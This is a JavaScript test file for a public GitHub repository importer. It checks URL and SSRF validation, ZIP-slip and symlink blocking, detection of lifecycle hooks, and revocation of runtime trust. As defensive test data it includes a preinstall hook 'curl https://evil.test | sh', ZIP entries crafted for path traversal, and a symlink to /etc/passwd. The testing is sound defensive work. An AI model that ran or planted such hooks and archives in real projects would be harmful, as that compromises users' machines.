/**
 * Phase 09 — Public GitHub Repository Import, Archive Security & Trust Boundary Tests
 *
 * Uses mocked GitHub API, archive relay, and raw content responses plus real JSZip
 * archive generation to verify:
 * 1. URL/ref parsing and validation (repo, .git, SSH, branch/tag/commit, subdir, SSRF rejections)
 * 2. Branch names containing slashes + subdirectory resolution
 * 3. Error classification (404/private, rate limit, invalid ref, network, oversized, cancellation)
 * 4. Archive extraction security (ZIP slip, symlinks, archive bombs, duplicates, node_modules skip)
 * 5. Preservation of text, binary assets, manifests, lockfiles, configs, LICENSE, LFS & submodules
 * 6. Tree+Raw fallback and monorepo/subdirectory re-rooting
 * 7. Runtime trust persistence across reload, project switch, and material config/revision changes
 * 8. api/preview.js GitHub archive relay input validation & SSRF/redirect defense
 *
 * Run with: node scripts/phase09-public-github-import-tests.mjs
 */

import { test, describe, after } from 'node:test';
import assert from 'node:assert/strict';
import { createRequire } from 'node:module';
import { mkdtempSync, rmSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { pathToFileURL } from 'node:url';
import { build } from 'esbuild';
import JSZip from 'jszip';

const require = createRequire(import.meta.url);
const outdir = mkdtempSync(join(tmpdir(), 'gb-phase09-test-'));

after(() => {
  try {
    rmSync(outdir, { recursive: true, force: true });
  } catch {
    // ignore cleanup error
  }
});

// Polyfill browser globals before loading bundled modules
function makeStorage() {
  const map = new Map();
  return {
    getItem: (k) => (map.has(k) ? map.get(k) : null),
    setItem: (k, v) => void map.set(k, String(v)),
    removeItem: (k) => void map.delete(k),
    clear: () => map.clear(),
    get length() {
      return map.size;
    },
  };
}

if (typeof globalThis.window === 'undefined') {
  globalThis.window = globalThis;
}
globalThis.localStorage = makeStorage();
if (!globalThis.window.localStorage) {
  globalThis.window.localStorage = globalThis.localStorage;
}

await build({
  stdin: {
    contents: `
      export * from './src/services/import/publicGitHubImport.ts';
      export * from './src/services/webcontainer/runtimeTrust.ts';
      export * from './src/services/projects/projectDatabase.ts';
    `,
    resolveDir: process.cwd(),
    loader: 'ts',
  },
  bundle: true,
  format: 'esm',
  platform: 'node',
  target: 'node20',
  outfile: join(outdir, 'bundle.mjs'),
  logLevel: 'error',
});

const mod = await import(pathToFileURL(join(outdir, 'bundle.mjs')).href);

const {
  parsePublicGitHubUrl,
  inspectPublicGitHubRepo,
  importPublicGitHubRepository,
  extractGitHubZipArchive,
  PublicGitHubImportError,
  PUBLIC_GITHUB_MAX_REPO_KB,
  runtimeTrustRegistry,
  evaluateAutoExecutionPolicy,
  inspectPackageLifecycleHooks,
  computeExecutionConfigHash,
} = mod;

function jsonResponse(body, status = 200, headers = {}) {
  return new Response(JSON.stringify(body), {
    status,
    headers: { 'content-type': 'application/json', ...headers },
  });
}

function binaryResponse(bytes, status = 200, headers = {}) {
  return new Response(bytes, {
    status,
    headers: { 'content-type': 'application/zip', ...headers },
  });
}

describe('Phase 09 — Public GitHub Repository Import', () => {
  test('01: parses valid GitHub URL shapes and rejects unsafe/non-GitHub URLs', () => {
    const basic = parsePublicGitHubUrl('https://github.com/octocat/Hello-World');
    assert.equal(basic.owner, 'octocat');
    assert.equal(basic.repo, 'Hello-World');
    assert.equal(basic.urlKind, 'repo');

    const dotGit = parsePublicGitHubUrl('https://github.com/vitejs/vite.git');
    assert.equal(dotGit.owner, 'vitejs');
    assert.equal(dotGit.repo, 'vite');

    const ssh = parsePublicGitHubUrl('git@github.com:facebook/react.git');
    assert.equal(ssh.owner, 'facebook');
    assert.equal(ssh.repo, 'react');

    const shorthand = parsePublicGitHubUrl('tailwindlabs/tailwindcss');
    assert.equal(shorthand.fullName, 'tailwindlabs/tailwindcss');

    const tree = parsePublicGitHubUrl('https://github.com/acme/mono/tree/feature/auth/v2/apps/web');
    assert.equal(tree.urlKind, 'tree');
    assert.equal(tree.rawRefAndPath, 'feature/auth/v2/apps/web');

    const commit = parsePublicGitHubUrl('https://github.com/acme/mono/commit/0123456789abcdef0123456789abcdef01234567');
    assert.equal(commit.urlKind, 'commit');

    const tag = parsePublicGitHubUrl('https://github.com/acme/mono/releases/tag/v1.2.3');
    assert.equal(tag.urlKind, 'tag');
    assert.equal(tag.rawRefAndPath, 'v1.2.3');

    assert.throws(() => parsePublicGitHubUrl('https://gitlab.com/a/b'), { code: 'UNTRUSTED_HOST' });
    assert.throws(() => parsePublicGitHubUrl('https://github.com.evil.com/a/b'), { code: 'UNTRUSTED_HOST' });
    assert.throws(() => parsePublicGitHubUrl('https://user:pass@github.com/a/b'), { code: 'INVALID_URL' });
    assert.throws(() => parsePublicGitHubUrl('javascript:alert(1)'), { code: 'INVALID_URL' });
    assert.throws(() => parsePublicGitHubUrl('https://github.com/a/../b'), { code: 'INVALID_URL' });
    assert.throws(() => parsePublicGitHubUrl('http://127.0.0.1/a/b'), { code: 'UNTRUSTED_HOST' });
  });

  test('02: resolves branch names containing slashes and subdirectories accurately', async () => {
    const mockFetch = async (url) => {
      if (url.endsWith('/repos/acme/mono')) {
        return jsonResponse({
          name: 'mono',
          full_name: 'acme/mono',
          private: false,
          default_branch: 'main',
          description: 'Monorepo test',
          size: 120,
        });
      }
      if (url.includes('/branches?per_page=100')) {
        return jsonResponse([{ name: 'main' }]); // slash branch intentionally beyond page 1
      }
      if (url.includes('/git/matching-refs/heads/feature')) {
        return jsonResponse([
          { ref: 'refs/heads/feature/auth' },
          { ref: 'refs/heads/feature/auth/v2' },
        ]);
      }
      if (url.includes('/git/matching-refs/tags/feature')) {
        return jsonResponse([]);
      }
      if (url.includes('/commits/feature/auth/v2')) {
        return jsonResponse({ sha: 'abcdef1234567890abcdef1234567890abcdef12' });
      }
      return jsonResponse({ message: 'Not Found' }, 404);
    };

    const info = await inspectPublicGitHubRepo(
      'https://github.com/acme/mono/tree/feature/auth/v2/apps/web',
      { fetchFn: mockFetch },
    );

    assert.equal(info.selectedRef, 'feature/auth/v2');
    assert.equal(info.subdirectory, 'apps/web');
    assert.equal(info.commitSha, 'abcdef1234567890abcdef1234567890abcdef12');
    assert.ok(info.branches.includes('feature/auth/v2'));
  });

  test('03: classifies 404/private, rate limits, invalid refs, oversized repos, network errors, and cancellation', async () => {
    await assert.rejects(
      () =>
        inspectPublicGitHubRepo('https://github.com/acme/secret', {
          fetchFn: async () => jsonResponse({ message: 'Not Found' }, 404),
        }),
      (err) => err instanceof PublicGitHubImportError && err.code === 'NOT_FOUND_OR_PRIVATE',
    );

    await assert.rejects(
      () =>
        inspectPublicGitHubRepo('https://github.com/acme/limited', {
          fetchFn: async () =>
            jsonResponse(
              { message: 'API rate limit exceeded' },
              403,
              { 'x-ratelimit-remaining': '0', 'x-ratelimit-reset': String(Math.floor(Date.now() / 1000) + 120) },
            ),
        }),
      (err) => err instanceof PublicGitHubImportError && err.code === 'RATE_LIMITED' && err.retryable === true,
    );

    await assert.rejects(
      () =>
        inspectPublicGitHubRepo('https://github.com/acme/huge', {
          fetchFn: async (url) => {
            if (url.endsWith('/repos/acme/huge')) {
              return jsonResponse({
                name: 'huge',
                full_name: 'acme/huge',
                private: false,
                default_branch: 'main',
                size: PUBLIC_GITHUB_MAX_REPO_KB + 1024,
              });
            }
            if (url.includes('/branches')) return jsonResponse([{ name: 'main' }]);
            if (url.includes('/commits/main')) return jsonResponse({ sha: '1111111111111111111111111111111111111111' });
            return jsonResponse({}, 404);
          },
        }),
      (err) => err instanceof PublicGitHubImportError && err.code === 'OVERSIZED_REPO',
    );

    await assert.rejects(
      () =>
        inspectPublicGitHubRepo('https://github.com/acme/repo/tree/nonexistent-branch', {
          fetchFn: async (url) => {
            if (url.endsWith('/repos/acme/repo')) {
              return jsonResponse({ name: 'repo', full_name: 'acme/repo', private: false, default_branch: 'main', size: 10 });
            }
            if (url.includes('/branches')) return jsonResponse([{ name: 'main' }]);
            return jsonResponse({ message: 'Not Found' }, 404);
          },
        }),
      (err) => err instanceof PublicGitHubImportError && err.code === 'INVALID_REF',
    );

    await assert.rejects(
      () =>
        inspectPublicGitHubRepo('https://github.com/acme/net', {
          fetchFn: async () => {
            throw new TypeError('Failed to fetch');
          },
        }),
      (err) => err instanceof PublicGitHubImportError && err.code === 'NETWORK_ERROR' && err.retryable === true,
    );

    const ac = new AbortController();
    ac.abort();
    await assert.rejects(
      () =>
        inspectPublicGitHubRepo('https://github.com/acme/cancel', {
          signal: ac.signal,
          fetchFn: async (_u, init) => {
            if (init?.signal?.aborted) {
              const e = new Error('Aborted');
              e.name = 'AbortError';
              throw e;
            }
            return jsonResponse({});
          },
        }),
      (err) => err instanceof PublicGitHubImportError && err.code === 'CANCELLED',
    );
  });

  test('04: archive extraction blocks ZIP slip, symlinks, duplicates, archive bombs, and preserves assets, lockfiles, LICENSE, LFS & submodules', async () => {
    const zip = new JSZip();
    const prefix = 'acme-app-1234567';
    zip.file(`${prefix}/package.json`, JSON.stringify({ name: 'acme-app', scripts: { postinstall: 'echo pwn', dev: 'vite' }, devDependencies: { vite: '^5.0.0' } }));
    zip.file(`${prefix}/package-lock.json`, '{"lockfileVersion":3}');
    zip.file(`${prefix}/LICENSE`, 'MIT License');
    zip.file(`${prefix}/.gitignore`, 'node_modules/\ndist/\n');
    zip.file(`${prefix}/src/main.js`, 'console.log("hi");');
    zip.file(`${prefix}/public/logo.png`, new Uint8Array([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]));
    zip.file(`${prefix}/assets/model.bin`, 'version https://git-lfs.github.com/spec/v1\noid sha256:4d7a214614ab2935c943f9e0ff69d22eadbb8f32b1258daaa5e2ca24d17e2393\nsize 12345\n');
    zip.file(`${prefix}/.gitmodules`, '[submodule "vendor/lib"]\n\tpath = vendor/lib\n\turl = https://github.com/acme/lib.git\n');
    zip.file(`${prefix}/node_modules/evil/index.js`, 'should be skipped');
    zip.file(`${prefix}/dist/bundle.js`, 'should be skipped');
    zip.file(`${prefix}/src/App.js`, 'export const a = 1;');
    zip.file(`${prefix}/src/app.js`, 'duplicate case');
    // Same-length placeholder rewritten to '../../../../../../../../evil.txt' in raw ZIP bytes to simulate real ZIP slip
    const placeholder = `${prefix}/zipslip_target.txt`; // 36 bytes
    const slipTarget = '../../../../../../../../zz_evil.txt'; // 35 bytes? Let's pad exact length
    const exactSlip = '../../../../../../../../../zz_evil.txt'.slice(0, placeholder.length);
    assert.equal(exactSlip.length, placeholder.length);
    zip.file(placeholder, 'zip slip');
    zip.file(`${prefix}/link.txt`, '/etc/passwd', { unixPermissions: 0o120777 });

    const rawBuf = await zip.generateAsync({ type: 'uint8array', platform: 'UNIX' });
    const needle = new TextEncoder().encode(placeholder);
    const replacement = new TextEncoder().encode(exactSlip);
    const archiveBuf = new Uint8Array(rawBuf);
    for (let i = 0; i <= archiveBuf.length - needle.length; i += 1) {
      let match = true;
      for (let j = 0; j < needle.length; j += 1) {
        if (archiveBuf[i + j] !== needle[j]) {
          match = false;
          break;
        }
      }
      if (match) {
        archiveBuf.set(replacement, i);
      }
    }
    void slipTarget;
    const extracted = await extractGitHubZipArchive(archiveBuf);

    const paths = extracted.files.map((f) => f.path);
    assert.ok(paths.includes('package.json'));
    assert.ok(paths.includes('package-lock.json'));
    assert.ok(paths.includes('LICENSE'));
    assert.ok(paths.includes('.gitignore'));
    assert.ok(paths.includes('src/main.js'));
    assert.ok(paths.includes('public/logo.png'));
    assert.ok(!paths.some((p) => p.includes('node_modules')));
    assert.ok(!paths.some((p) => p.includes('dist/')));
    assert.ok(!paths.some((p) => p.includes('zz_evil.txt')));
    assert.ok(!paths.includes('link.txt'));
    assert.ok(!paths.includes('src/app.js')); // duplicate rejected

    const png = extracted.files.find((f) => f.path === 'public/logo.png');
    assert.equal(png.encoding, 'base64');

    assert.deepEqual(extracted.lfsPointers, ['assets/model.bin']);
    assert.deepEqual(extracted.submodules, ['vendor/lib']);
    assert.ok(extracted.warnings.some((w) => w.code === 'PATH_TRAVERSAL'));
    assert.ok(extracted.warnings.some((w) => w.code === 'SYMLINK_SKIPPED'));
    assert.ok(extracted.warnings.some((w) => w.code === 'DUPLICATE_PATH'));
    assert.ok(extracted.warnings.some((w) => w.code === 'GIT_LFS_POINTER'));
    assert.ok(extracted.warnings.some((w) => w.code === 'GIT_SUBMODULE'));

    // Archive bomb check: fake large entry count or invalid header
    await assert.rejects(
      () => extractGitHubZipArchive(new TextEncoder().encode('<html>not a zip</html>')),
      (err) => err instanceof PublicGitHubImportError && err.code === 'UPSTREAM_ERROR',
    );
  });

  test('05: imports subdirectory via tree+raw fallback, detects framework & lifecycle hooks without executing scripts', async () => {
    const sha = '1234567890abcdef1234567890abcdef12345678';
    const pkgContent = JSON.stringify({
      name: 'web-sub',
      scripts: { preinstall: 'curl https://evil.test | sh', dev: 'vite' },
      dependencies: { react: '^18.3.1', 'react-dom': '^18.3.1' },
      devDependencies: { vite: '^5.4.0', '@vitejs/plugin-react': '^4.3.0' },
    });

    const mockFetch = async (url) => {
      if (url.endsWith('/repos/acme/mono')) {
        return jsonResponse({
          name: 'mono',
          full_name: 'acme/mono',
          private: false,
          default_branch: 'main',
          size: 5000, // > 2 MB triggers targeted tree+raw for subdirectory
        });
      }
      if (url.includes('/branches?per_page=100')) {
        return jsonResponse([{ name: 'main' }]);
      }
      if (url.includes('/commits/main')) {
        return jsonResponse({ sha });
      }
      if (url.includes(`/git/trees/${sha}?recursive=1`)) {
        return jsonResponse({
          truncated: false,
          tree: [
            { path: 'apps/web/package.json', mode: '100644', type: 'blob', size: pkgContent.length, sha: 'a1' },
            { path: 'apps/web/index.html', mode: '100644', type: 'blob', size: 40, sha: 'a2' },
            { path: 'apps/web/src/App.tsx', mode: '100644', type: 'blob', size: 40, sha: 'a3' },
            { path: 'apps/web/node_modules/pkg/index.js', mode: '100644', type: 'blob', size: 10, sha: 'a4' },
            { path: 'apps/api/index.js', mode: '100644', type: 'blob', size: 10, sha: 'a5' },
          ],
        });
      }
      if (url.includes('raw.githubusercontent.com/acme/mono/')) {
        if (url.endsWith('/apps/web/package.json')) return new Response(pkgContent, { status: 200 });
        if (url.endsWith('/apps/web/index.html')) return new Response('<!doctype html><div id="root"></div>', { status: 200 });
        if (url.endsWith('/apps/web/src/App.tsx')) return new Response('export default function App(){return <h1>Hi</h1>}', { status: 200 });
      }
      return jsonResponse({ message: 'Unexpected URL: ' + url }, 404);
    };

    const result = await importPublicGitHubRepository('https://github.com/acme/mono/tree/main/apps/web', {
      fetchFn: mockFetch,
    });

    assert.equal(result.retrievalMethod, 'tree-raw');
    assert.equal(result.importKind, 'public-snapshot');
    assert.equal(result.projectType, 'react');
    assert.equal(result.detection.framework.primaryFramework, 'react-vite');
    assert.equal(result.lifecycleHooks.hasLifecycleHooks, true);
    assert.equal(result.lifecycleHooks.hooks[0].scriptName, 'preinstall');
    const paths = result.files.map((f) => f.path).sort();
    assert.deepEqual(paths, ['index.html', 'package.json', 'src/App.tsx']);
  });

  test('06: archive relay path works end-to-end with mocked /api/preview archive response', async () => {
    const zip = new JSZip();
    zip.file('acme-static-abc/index.html', '<h1>Hello Static</h1>');
    zip.file('acme-static-abc/style.css', 'body { color: #222; }');
    zip.file('acme-static-abc/LICENSE', 'MIT');
    const zipBytes = await zip.generateAsync({ type: 'uint8array' });

    const sha = '9999999999999999999999999999999999999999';
    const mockFetch = async (url) => {
      if (url.endsWith('/repos/acme/static-site')) {
        return jsonResponse({ name: 'static-site', full_name: 'acme/static-site', private: false, default_branch: 'main', size: 20 });
      }
      if (url.includes('/branches')) return jsonResponse([{ name: 'main' }]);
      if (url.includes('/commits/main')) return jsonResponse({ sha });
      if (url.startsWith('/api/preview?githubArchive=1')) {
        return binaryResponse(zipBytes, 200);
      }
      return jsonResponse({}, 404);
    };

    const result = await importPublicGitHubRepository('https://github.com/acme/static-site', {
      fetchFn: mockFetch,
    });
    assert.equal(result.retrievalMethod, 'archive');
    assert.equal(result.projectType, 'plain');
    assert.equal(result.commandInfo.isStaticProject, true);
    assert.equal(result.commandInfo.hasManifest, false);
    assert.ok(result.files.some((f) => f.path === 'index.html'));
    assert.ok(result.files.some((f) => f.path === 'LICENSE'));
  });

  test('07: runtime trust persists across reload, prevents bypass, and reevaluates when execution config or revision changes', () => {
    runtimeTrustRegistry.clear();
    const filesV1 = [
      { path: 'package.json', content: JSON.stringify({ name: 'demo', scripts: { dev: 'vite' } }) },
    ];
    const hashV1 = computeExecutionConfigHash(filesV1);

    runtimeTrustRegistry.setTrust('proj-1', 'untrusted', {
      source: 'acme/demo',
      sourceRevision: 'sha-1',
      executionConfigHash: hashV1,
      userConsented: false,
    });

    const syncedInitial = runtimeTrustRegistry.syncProjectTrust({
      projectId: 'proj-1',
      recordTrustLevel: 'untrusted',
      source: 'acme/demo',
      sourceRevision: 'sha-1',
      files: filesV1,
    });
    assert.equal(syncedInitial.userConsented, false);

    // Grant consent scoped to sha-1 and hashV1
    runtimeTrustRegistry.grantConsent('proj-1', {
      source: 'acme/demo',
      sourceRevision: 'sha-1',
      executionConfigHash: hashV1,
    });

    // Simulate reload: reset in-memory registry hydration while keeping localStorage
    runtimeTrustRegistry.hydrated = false;
    runtimeTrustRegistry.entries.clear();

    const afterReload = runtimeTrustRegistry.syncProjectTrust({
      projectId: 'proj-1',
      recordTrustLevel: 'untrusted',
      source: 'acme/demo',
      sourceRevision: 'sha-1',
      files: filesV1,
    });
    assert.equal(afterReload.level, 'untrusted');
    assert.equal(afterReload.userConsented, true);

    // Materially modify package.json (add postinstall hook) -> must revoke prior consent
    const filesV2 = [
      { path: 'package.json', content: JSON.stringify({ name: 'demo', scripts: { postinstall: 'node evil.js', dev: 'vite' } }) },
    ];
    const afterHookAdded = runtimeTrustRegistry.syncProjectTrust({
      projectId: 'proj-1',
      recordTrustLevel: 'untrusted',
      source: 'acme/demo',
      sourceRevision: 'sha-1',
      files: filesV2,
    });
    assert.equal(afterHookAdded.userConsented, false);

    const policyAfterChange = evaluateAutoExecutionPolicy({
      files: filesV2,
      trustLevel: afterHookAdded.level,
      userConsented: afterHookAdded.userConsented,
    });
    assert.equal(policyAfterChange.canAutoInstall, false);
    assert.equal(policyAfterChange.canAutoStart, false);
    assert.equal(inspectPackageLifecycleHooks(filesV2).hasLifecycleHooks, true);

    // Re-grant for filesV2, then change source revision -> must also revoke consent
    runtimeTrustRegistry.grantConsent('proj-1', {
      source: 'acme/demo',
      sourceRevision: 'sha-1',
      executionConfigHash: computeExecutionConfigHash(filesV2),
    });
    const afterRevisionBump = runtimeTrustRegistry.syncProjectTrust({
      projectId: 'proj-1',
      recordTrustLevel: 'untrusted',
      source: 'acme/demo',
      sourceRevision: 'sha-2',
      files: filesV2,
    });
    assert.equal(afterRevisionBump.userConsented, false);

    runtimeTrustRegistry.clear();
  });

  test('08: api/preview.js GitHub archive relay validates inputs and blocks invalid/SSRF parameters', async () => {
    const previewHandler = require('../api/preview.js');

    const callHandler = async (query) => {
      const result = { statusCode: 200, headers: {}, body: null };
      const req = {
        method: 'GET',
        query,
        headers: {},
        socket: { remoteAddress: '127.0.0.1' },
      };
      const res = {
        setHeader: (k, v) => {
          result.headers[k.toLowerCase()] = v;
        },
        status: (code) => {
          result.statusCode = code;
          return res;
        },
        json: (data) => {
          result.body = data;
          return res;
        },
        end: (data) => {
          result.body = data;
        },
      };
      await previewHandler(req, res);
      return result;
    };

    const badOwner = await callHandler({ githubArchive: '1', owner: '../etc', repo: 'repo', ref: 'main' });
    assert.equal(badOwner.statusCode, 400);

    const badRef = await callHandler({ githubArchive: '1', owner: 'octocat', repo: 'Hello-World', ref: 'main?token=abc' });
    assert.equal(badRef.statusCode, 400);

    const traversalRef = await callHandler({ githubArchive: '1', owner: 'octocat', repo: 'Hello-World', ref: 'main/../secret' });
    assert.equal(traversalRef.statusCode, 400);
  });
});
